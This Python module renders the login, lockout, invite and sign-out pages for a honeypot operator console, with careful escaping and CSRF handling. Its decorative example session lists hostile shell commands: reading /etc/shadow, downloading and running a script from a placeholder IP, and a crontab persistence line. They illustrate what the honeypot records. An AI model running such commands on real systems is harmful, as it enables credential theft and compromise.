"""
hydrasentinel/login_page.py — the sign-in, sign-out and no-account pages.

Plain server-rendered HTML, not a page of the web app, on purpose: the app is
behind the session gate, and a login page that needed the app's own files or
API calls would need holes in that gate. This page needs only /assets/.

Colours come from hydrasentinel/brand.py, shared with /docs.
"""
from html import escape

from hydrasentinel.brand import (CARD, CRITICAL, INK, INK_3, PAPER, SIDEBAR_FG,
                                 Y_50, Y_300, Y_400, Y_500, Y_700)


def _attr(value) -> str:
    """Escape a value going into an HTML attribute.

    `next` arrives from the query string, so without this a crafted link puts
    arbitrary markup in the page -- a reflected XSS on the login form, which is
    the one page guaranteed to be visited by someone about to type a password.
    quote=True is what escapes the quote that would end the attribute.
    """
    return escape(str(value or ""), quote=True)

_CSS = f"""
  *, *::before, *::after {{ box-sizing: border-box; }}
  html {{ height: 100%; }}
  body {{ min-height: 100%; }}
  body {{
    margin: 0; background: {PAPER}; color: {INK};
    font: 15px/1.5 'Inter', -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
    display: grid; grid-template-columns: minmax(0, 1.15fr) minmax(420px, 1fr);
    -webkit-font-smoothing: antialiased;
  }}
  .mono {{ font-family: 'JetBrains Mono', ui-monospace, 'SF Mono', Menlo, monospace; }}

  /* ── the welcome side: dark, the dashboard's own rail colour ───────── */
  .hero {{
    position: relative; overflow: hidden; min-height: 100vh; color: #F4EEE2;
    background: {INK}; display: flex; flex-direction: column;
    padding: clamp(28px, 4vw, 56px);
  }}
  /* a dot grid that drifts, and one slow amber light: depth without imagery */
  .hero::before {{
    content: ''; position: absolute; inset: -40px;
    background-image: radial-gradient(rgba(244,238,226,0.13) 1px, transparent 1.4px);
    background-size: 26px 26px; animation: drift 40s linear infinite;
    mask-image: radial-gradient(ellipse at 30% 45%, #000 20%, transparent 75%);
  }}
  .glow {{
    position: absolute; width: 640px; height: 640px; left: -120px; top: 10%;
    border-radius: 50%; filter: blur(60px); opacity: .32; pointer-events: none;
    background: radial-gradient(circle, {Y_400} 0%, rgba(245,178,27,0) 65%);
    animation: breathe 9s ease-in-out infinite;
  }}
  .hero > :not(.glow) {{ position: relative; }}
  .hero-top {{ display: flex; align-items: center; gap: 12px; }}
  .hero-top img {{ width: 36px; height: 36px; border-radius: 9px; background: {Y_400}; padding: 4px; }}
  .hero-top b {{ font-size: 16px; letter-spacing: -0.01em; }}
  .hero-top small {{ display: block; color: {SIDEBAR_FG}; font-size: 12px; }}

  .hero-main {{ margin: auto 0; padding: 48px 0 32px; max-width: 640px; }}
  .prompt {{ color: {Y_300}; font-size: 13px; letter-spacing: .02em; margin: 0 0 22px;
             display: inline-flex; align-items: center; gap: 10px; }}
  .prompt .dot {{ width: 8px; height: 8px; border-radius: 50%; background: #3DD68C;
                  box-shadow: 0 0 0 0 rgba(61,214,140,.6); animation: ping 2.2s ease-out infinite; }}
  .typed {{ display: inline-block; white-space: nowrap; padding-right: 3px;
            border-right: 2px solid {Y_300}; clip-path: inset(0 100% 0 0);
            animation: type 1.1s steps(var(--n), end) .2s forwards, caret .8s step-end infinite; }}
  h1.welcome {{ margin: 0; font-weight: 800; line-height: 1.02; letter-spacing: -0.035em;
                font-size: clamp(40px, 5.6vw, 76px); text-wrap: balance; }}
  .welcome .w {{ display: inline-block; opacity: 0; filter: blur(14px);
                 transform: translateY(26px) scale(.98);
                 animation: reveal 1s cubic-bezier(.16,1,.3,1) forwards; }}
  .welcome .brandword {{ color: {Y_400}; position: relative; }}
  /* the underline draws itself once the word has landed */
  .welcome .brandword::after {{
    content: ''; position: absolute; left: 2px; right: 2px; bottom: -6px; height: 6px;
    background: {Y_400}; border-radius: 3px; transform: scaleX(0); transform-origin: left;
    animation: draw .9s cubic-bezier(.16,1,.3,1) 1.35s forwards;
  }}
  /* the name flares once as it lands, then settles to a low warm glow */
  .welcome .brandword {{ animation: reveal 1s cubic-bezier(.16,1,.3,1) forwards,
                                    flare 2.4s cubic-bezier(.16,1,.3,1) 1.2s forwards; }}
  .lede {{ margin: 26px 0 0; max-width: 52ch; color: {SIDEBAR_FG}; font-size: 17px;
           opacity: 0; animation: rise .8s cubic-bezier(.16,1,.3,1) 1.25s forwards; }}

  /* an example session: what the console turns raw input into */
  .session {{
    margin-top: 38px; max-width: 560px; border: 2px solid rgba(244,238,226,.16);
    border-radius: 14px; background: rgba(255,255,255,.03); overflow: hidden;
    opacity: 0; animation: rise .8s cubic-bezier(.16,1,.3,1) 1.55s forwards;
  }}
  .session-h {{ display: flex; justify-content: space-between; align-items: center;
                padding: 10px 16px; border-bottom: 1px solid rgba(244,238,226,.1);
                font-size: 12px; color: {SIDEBAR_FG}; }}
  .session-h .live {{ color: #3DD68C; display: inline-flex; gap: 7px; align-items: center; }}
  .session-h .live::before {{ content: ''; width: 7px; height: 7px; border-radius: 50%; background: currentColor; }}
  .line {{ display: grid; grid-template-columns: 1fr auto; gap: 16px; align-items: center;
           padding: 9px 16px; font-size: 13px; opacity: 0; transform: translateX(-8px);
           animation: line-in .5s cubic-bezier(.16,1,.3,1) forwards; }}
  .line + .line {{ border-top: 1px dashed rgba(244,238,226,.07); }}
  .line code {{ background: none; padding: 0; border-radius: 0; font-size: 13px; color: #F4EEE2; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }}
  .line code::before {{ content: '$ '; color: {Y_400}; }}
  .chip {{ font-size: 11px; font-weight: 650; padding: 3px 9px; border-radius: 999px; white-space: nowrap;
           font-family: 'Inter', sans-serif; color: var(--c); background: color-mix(in srgb, var(--c) 16%, transparent); }}

  .hero-foot {{ display: flex; flex-wrap: wrap; gap: 10px 28px; color: {SIDEBAR_FG}; font-size: 13px;
                opacity: 0; animation: rise .8s cubic-bezier(.16,1,.3,1) 2s forwards; }}
  .hero-foot span {{ display: inline-flex; align-items: center; gap: 8px; }}
  .hero-foot svg {{ width: 16px; height: 16px; color: {Y_400}; }}

  /* ── the form side ─────────────────────────────────────────────────── */
  .side {{ display: flex; align-items: center; justify-content: center; padding: 40px 28px; }}
  .card {{
    width: 100%; max-width: 420px; background: {CARD}; border: 2px solid {INK};
    border-radius: 16px; box-shadow: 6px 6px 0 {INK}; padding: 36px 34px 30px;
    opacity: 0; animation: card-in .7s cubic-bezier(.16,1,.3,1) .35s forwards;
  }}
  .card.shake {{ animation: card-in .01s forwards, shake .45s cubic-bezier(.36,.07,.19,.97) .1s; }}
  .card h2 {{ margin: 0; font-size: 26px; letter-spacing: -0.02em; }}
  .sub {{ color: {INK_3}; font-size: 14px; margin: 4px 0 24px; }}
  .field {{ margin-bottom: 16px; }}
  label {{ display: block; font-size: 13px; font-weight: 600; margin-bottom: 6px; }}
  .control {{ position: relative; }}
  input[type=text], input[type=password] {{
    width: 100%; height: 46px; padding: 0 14px; font: inherit; font-size: 15px; color: {INK};
    background: {PAPER}; border: 2px solid {INK}; border-radius: 10px;
    transition: box-shadow .15s ease, background .15s ease;
  }}
  input::placeholder {{ color: #8A8375; }}
  input:hover {{ background: #fff; }}
  input:focus {{ outline: none; background: #fff; box-shadow: 0 0 0 4px rgba(245,178,27,.45); }}
  input[readonly] {{ background: {Y_50}; color: {INK_3}; }}
  .control input[type=password], .control input.pw {{ padding-right: 64px; }}
  .reveal {{
    position: absolute; right: 7px; top: 7px; height: 32px; padding: 0 10px; border: 0;
    border-radius: 7px; background: transparent; color: {INK_3}; font: 600 12px 'Inter', sans-serif;
    cursor: pointer;
  }}
  .reveal:hover {{ background: rgba(23,21,18,.06); color: {INK}; }}
  .reveal:focus-visible {{ outline: 2px solid {Y_500}; }}
  .caps {{ display: none; margin-top: 6px; font-size: 12px; color: {Y_700}; font-weight: 600; }}
  .caps.on {{ display: block; }}
  button.go {{
    width: 100%; height: 48px; margin-top: 6px; font: 700 15px 'Inter', sans-serif; color: {INK};
    background: {Y_400}; border: 2px solid {INK}; border-radius: 10px; cursor: pointer;
    box-shadow: 3px 3px 0 {INK}; display: inline-flex; align-items: center; justify-content: center; gap: 10px;
    transition: transform .12s ease, box-shadow .12s ease, background .15s ease;
  }}
  button.go:hover {{ background: {Y_300}; transform: translate(-1px, -1px); box-shadow: 4px 4px 0 {INK}; }}
  button.go:active {{ transform: translate(3px, 3px); box-shadow: 0 0 0 {INK}; }}
  button.go:focus-visible {{ outline: 3px solid {Y_500}; outline-offset: 3px; }}
  button.go .arrow {{ transition: transform .2s cubic-bezier(.16,1,.3,1); }}
  button.go:hover .arrow {{ transform: translateX(4px); }}
  button.go[disabled] {{ cursor: progress; background: {Y_300}; }}
  button.go .spin {{ display: none; width: 16px; height: 16px; border-radius: 50%;
                     border: 2px solid {INK}; border-right-color: transparent; animation: spin .7s linear infinite; }}
  button.go[disabled] .spin {{ display: inline-block; }}
  button.go[disabled] .arrow {{ display: none; }}
  button.plain {{
    width: 100%; height: 44px; margin-top: 10px; font: 600 14px 'Inter', sans-serif; color: {INK};
    background: transparent; border: 2px solid {INK}; border-radius: 10px; cursor: pointer;
  }}
  button.plain:hover {{ background: {Y_50}; }}
  .err {{
    display: flex; gap: 10px; align-items: flex-start; background: #FDECEA; color: #A3190F;
    border: 2px solid {CRITICAL}; border-radius: 10px; padding: 10px 12px; font-size: 14px;
    font-weight: 550; margin-bottom: 18px;
  }}
  .err::before {{ content: '!'; flex: none; width: 20px; height: 20px; border-radius: 50%;
                  background: {CRITICAL}; color: #fff; display: grid; place-items: center;
                  font-weight: 800; font-size: 13px; }}
  .note {{ color: {INK_3}; font-size: 13px; margin-top: 16px; line-height: 1.55; }}
  .secure {{ display: flex; align-items: center; gap: 8px; margin-top: 22px; padding-top: 18px;
             border-top: 1px solid rgba(23,21,18,.1); color: {INK_3}; font-size: 12.5px; }}
  .secure svg {{ width: 15px; height: 15px; flex: none; }}
  code {{ background: {INK}; color: #F4EEE2; border-radius: 6px; padding: 3px 7px; font-size: 13px;
          font-family: 'JetBrains Mono', ui-monospace, Menlo, monospace; }}
  a {{ color: {Y_700}; }}

  @keyframes drift   {{ to {{ transform: translate(26px, 26px); }} }}
  @keyframes breathe {{ 50% {{ transform: translate(60px, -30px) scale(1.12); opacity: .42; }} }}
  @keyframes ping    {{ 70%, 100% {{ box-shadow: 0 0 0 10px rgba(61,214,140,0); }} }}
  @keyframes type    {{ to {{ clip-path: inset(0 0 0 0); }} }}
  @keyframes caret   {{ 50% {{ border-color: transparent; }} }}
  @keyframes reveal  {{ to {{ opacity: 1; filter: blur(0); transform: none; }} }}
  @keyframes draw    {{ to {{ transform: scaleX(1); }} }}
  @keyframes flare   {{ 0% {{ text-shadow: 0 0 0 rgba(245,178,27,0); }} 30% {{ text-shadow: 0 0 42px rgba(245,178,27,.75); }}
                        100% {{ text-shadow: 0 0 22px rgba(245,178,27,.28); }} }}
  @keyframes rise    {{ from {{ opacity: 0; transform: translateY(12px); }} to {{ opacity: 1; transform: none; }} }}
  @keyframes line-in {{ to {{ opacity: 1; transform: none; }} }}
  @keyframes card-in {{ from {{ opacity: 0; transform: translateY(18px); }} to {{ opacity: 1; transform: none; }} }}
  @keyframes shake   {{ 20%, 60% {{ transform: translateX(-8px); }} 40%, 80% {{ transform: translateX(8px); }} }}
  @keyframes spin    {{ to {{ transform: rotate(1turn); }} }}

  @media (max-width: 960px) {{
    body {{ grid-template-columns: 1fr; }}
    .hero {{ min-height: auto; }}
    .hero-main {{ padding: 28px 0 8px; }}
    .session, .hero-foot {{ display: none; }}
  }}
  /* Reduced motion: everything is simply there. */
  @media (prefers-reduced-motion: reduce) {{
    *, *::before, *::after {{ animation: none !important; transition: none !important; }}
    .welcome .w, .lede, .session, .line, .hero-foot, .card {{ opacity: 1; filter: none; transform: none; }}
    .typed {{ clip-path: none; border: 0; }}
    .welcome .brandword::after {{ transform: none; }}
  }}
"""

_FONTS = ("<link rel=preconnect href='https://fonts.googleapis.com'>"
          "<link rel=preconnect href='https://fonts.gstatic.com' crossorigin>"
          "<link rel=stylesheet href='https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800"
          "&family=JetBrains+Mono:wght@400;600&display=swap'>")

# Show/hide password, Caps Lock warning, a busy button on submit, and a shake
# when the page comes back with an error. No framework: this page must load
# with nothing but itself.
_JS = """
document.querySelectorAll('.reveal').forEach(function (b) {
  b.addEventListener('click', function () {
    var i = document.getElementById(b.dataset.for);
    var show = i.type === 'password';
    i.type = show ? 'text' : 'password'; i.classList.add('pw');
    b.textContent = show ? 'Hide' : 'Show';
    b.setAttribute('aria-pressed', show ? 'true' : 'false'); i.focus();
  });
});
document.querySelectorAll('input[type=password]').forEach(function (i) {
  var c = document.getElementById(i.id + '-caps');
  if (!c) return;
  function check(e) { c.classList.toggle('on', !!(e.getModifierState && e.getModifierState('CapsLock'))); }
  i.addEventListener('keydown', check); i.addEventListener('keyup', check);
  i.addEventListener('blur', function () { c.classList.remove('on'); });
});
document.querySelectorAll('form[data-busy]').forEach(function (f) {
  f.addEventListener('submit', function () {
    var b = f.querySelector('button.go');
    if (b) { b.disabled = true; b.querySelector('.label').textContent = f.dataset.busy; }
  });
});
var card = document.querySelector('.card');
if (card && card.querySelector('.err') && !matchMedia('(prefers-reduced-motion: reduce)').matches) {
  card.classList.add('shake');
}
"""


def _page(title: str, body: str) -> str:
    return (f"<!doctype html><html lang=en><head><meta charset=utf-8>"
            f"<meta name=viewport content='width=device-width,initial-scale=1'>"
            f"<meta name=color-scheme content=light>"
            f"<title>{title} · HydraSentinel</title>"
            f"<link rel=icon href='/assets/favicon.ico'>{_FONTS}"
            f"<style>{_CSS}</style></head><body>"
            f"{_HERO}"
            f"<main class=side><div class=card>{body}</div></main>"
            f"<script>{_JS}</script>"
            f"</body></html>")


def _ico(inner: str) -> str:
    return ("<svg viewBox='0 0 24 24' fill='none' stroke='currentColor' stroke-width='2' "
            f"stroke-linecap='round' stroke-linejoin='round' aria-hidden=true>{inner}</svg>")


ICON_LOCK   = _ico("<rect x='5' y='10' width='14' height='10' rx='2'/><path d='M8 10V7a4 4 0 0 1 8 0v3'/>")
ICON_TERM   = _ico("<rect x='3' y='4' width='18' height='14' rx='2'/><path d='M7 9l3 2.5L7 14'/><path d='M12.5 14H16'/>")
ICON_TARGET = _ico("<circle cx='12' cy='12' r='8'/><circle cx='12' cy='12' r='3.5'/><path d='M12 2v3M12 19v3M2 12h3M19 12h3'/>")
ICON_BOLT   = _ico("<path d='M13 3L5 13.5h6L10 21l8-10.5h-6z'/>")

# An illustrative session, fixed text. This page is unauthenticated, so it
# must never show anything read from the capture.
_EXAMPLE = (
    ("uname -a", "Discovery", "#7AA2FF"),
    ("cat /etc/shadow", "Credential Access", "#F472B6"),
    ("wget http://203.0.113.7/x.sh -O /tmp/x", "Command and Control", "#FB923C"),
    ("chmod +x /tmp/x && /tmp/x", "Execution", "#A78BFA"),
    ("crontab -l; echo '@reboot /tmp/x' | crontab -", "Persistence", "#F5B21B"),
)


_PROMPT = "sensor armed · recording sessions"


def _hero() -> str:
    words = ("Welcome", "to")
    w = "".join(f"<span class=w style='animation-delay:{0.25 + i * 0.14:.2f}s'>{x}</span> "
                for i, x in enumerate(words))
    w += ("<br><span class='w brandword' style='animation-delay:.6s'>HydraSentinel"
          "</span>")
    lines = "".join(
        f"<div class=line style='animation-delay:{1.9 + i * 0.45:.2f}s'><code class=mono>{escape(cmd)}</code>"
        f"<span class=chip style='--c:{c}'>{escape(t)}</span></div>"
        for i, (cmd, t, c) in enumerate(_EXAMPLE))
    return (
        "<aside class=hero aria-label='HydraSentinel'><div class=glow aria-hidden=true></div>"
        "<div class=hero-top><img src='/assets/hydrapot_logo.png' alt=''>"
        "<div><b>HydraSentinel</b><small>HydraPoT operator console</small></div></div>"
        "<div class=hero-main>"
        f"<p class='prompt mono'><span class=dot></span><span class=typed style='--n:{len(_PROMPT)}'>{_PROMPT}</span></p>"
        f"<h1 class=welcome>{w}</h1>"
        "<p class=lede>Every command an attacker types on your honeypot, mapped to MITRE ATT&amp;CK "
        "and ranked by what needs you first.</p>"
        "<div class=session aria-hidden=true><div class=session-h><span class=mono>example session · 203.0.113.7</span>"
        f"<span class=live>tagging</span></div>{lines}</div>"
        "</div>"
        "<div class=hero-foot>"
        f"<span>{ICON_TERM}Every keystroke recorded</span>"
        f"<span>{ICON_TARGET}Mapped to ATT&amp;CK</span>"
        f"<span>{ICON_BOLT}Streamed live</span>"
        "</div></aside>")


_HERO = _hero()

_SECURE = (f"<div class=secure>{ICON_LOCK}<span>Authorised operators only. Repeated failed "
           "sign-ins lock this address out.</span></div>")


def _password(field_id: str, name: str, autocomplete: str, label: str, **extra) -> str:
    attrs = " ".join(f"{k}" for k, v in extra.items() if v)
    return (f"<div class=field><label for={field_id}>{label}</label><div class=control>"
            f"<input id={field_id} name={name} type=password autocomplete={autocomplete} required {attrs}>"
            f"<button type=button class=reveal data-for={field_id} aria-pressed=false "
            f"aria-label='Show password'>Show</button></div>"
            f"<div class=caps id={field_id}-caps role=status>Caps Lock is on</div></div>")


def _go(label: str) -> str:
    return (f"<button class=go type=submit><span class=spin aria-hidden=true></span>"
            f"<span class=label>{label}</span><span class=arrow aria-hidden=true>→</span></button>")


def login(csrf: str, *, next_path: str = "/", error: str = "",
          attempts_left: int = None) -> str:
    """The sign-in form.

    `next_path` is echoed into a hidden field so a deep link survives the
    login. The caller is responsible for having validated it -- see
    api_server._safe_next; an unvalidated value here would make this page an
    open redirect.
    """
    err = f"<div class=err>{escape(str(error))}</div>" if error else ""
    left = ""
    if attempts_left is not None and error:
        left = (f"<div class=note>{attempts_left} attempt"
                f"{'' if attempts_left == 1 else 's'} left before this address "
                f"is locked out.</div>")
    return _page("Sign in", f"""
      <h2>Sign in</h2>
      <p class=sub>Continue to the operator console.</p>
      {err}
      <form method=post action='/_hp/login' autocomplete=on data-busy='Signing in…'>
        <input type=hidden name=csrf_token value='{_attr(csrf)}'>
        <input type=hidden name=next value='{_attr(next_path)}'>
        <div class=field><label for=username>Operator</label>
        <input id=username name=username type=text autocomplete=username
               autocapitalize=off spellcheck=false autofocus required></div>
        {_password("password", "password", "current-password", "Password")}
        {_go("Sign in")}
      </form>
      {left}
      {_SECURE}
    """)


def locked(minutes: int) -> str:
    """Shown instead of the form while an address is locked out. Deliberately
    says nothing about whether the username was real."""
    return _page("Locked out", f"""
      <h2>Locked out</h2>
      <p class=sub>Sign-in is paused for this address.</p>
      <div class=err>Too many failed sign-ins from this address.</div>
      <div class=note>Try again in up to {minutes} minutes. If this was you,
      the wait is the whole point -- it is what stops a password being guessed
      at machine speed.</div>
    """)


def no_account() -> str:
    """Served in place of the entire dashboard until an account exists.

    Not a "create your account" form: a web-based first-run setup hands the
    account to whoever reaches the port first. The CLI is already an
    authenticated channel, so it is the one that creates the account.
    """
    return _page("Setup required", f"""
      <h2>One step left</h2>
      <p class=sub>Create the first operator account.</p>
      <div class=err>No operator account exists yet.</div>
      <div class=note>
        The dashboard shows captured credentials and runs a SQL console over
        them, so it will not serve anything until there is an account to sign
        in as. Create one on the sensor host:
        <p><code>hp --dashboard-passwd</code></p>
        Accounts are created from the command line on purpose. A setup page
        served here would belong to whoever opened it first.
      </div>
    """)


def confirm_logout(csrf: str, username: str) -> str:
    """A POST is what actually signs out; this page exists to carry the CSRF
    token for it. A plain GET /logout link would let any page on the internet
    sign you out by embedding an image."""
    return _page("Sign out", f"""
      <h2>Sign out?</h2>
      <p class=sub>Signed in as <b>{escape(str(username))}</b></p>
      <form method=post action='/_hp/logout' data-busy='Signing out…'>
        <input type=hidden name=csrf_token value='{_attr(csrf)}'>
        {_go("Sign out")}
      </form>
      <form method=get action='/'>
        <button class=plain type=submit>Back to dashboard</button>
      </form>
    """)


def signed_out() -> str:
    return _page("Signed out", f"""
      <h2>Signed out</h2>
      <p class=sub>Your session has ended.</p>
      <div class=note style='margin:0 0 20px'>This session is revoked: its cookie is no longer
      accepted, even if it is replayed.</div>
      <form method=get action='/_hp/login'>
        {_go("Sign in again")}
      </form>
    """)


def invite(csrf: str, token: str, username: str, *, error: str = "") -> str:
    """The page a colleague lands on from an invite link: the name is fixed by
    the invite, they choose only their own password."""
    err = f"<div class=err>{escape(str(error))}</div>" if error else ""
    # A named invite fixes the name; an open one (username "") lets the visitor choose.
    name_field = (f"<input id=username type=text value='{_attr(username)}' readonly>"
                  if username else
                  "<input id=username name=username type=text autocomplete=off "
                  "placeholder='3-32 letters, digits, . _ -' autofocus required>")
    return _page("Accept invite", f"""
      <h2>Join the console</h2>
      <p class=sub>You have been invited as an operator.</p>
      {err}
      <form method=post action='/_hp/invite/{_attr(token)}' autocomplete=off data-busy='Creating your account…'>
        <input type=hidden name=csrf_token value='{_attr(csrf)}'>
        <div class=field><label for=username>Operator</label>
        {name_field}</div>
        {_password("password", "password", "new-password", "Choose a password")}
        {_password("again", "again", "new-password", "Password again")}
        {_go("Create my account")}
      </form>
    """)


def invite_invalid() -> str:
    """Unknown, used and expired links all read the same."""
    return _page("Invite not valid", f"""
      <h2>Invite not valid</h2>
      <p class=sub>This link can't be used.</p>
      <div class=err>This invite link is not valid.</div>
      <div class=note>It may have been used already or have expired. Ask whoever
      runs this sensor for a new one.</div>
    """)
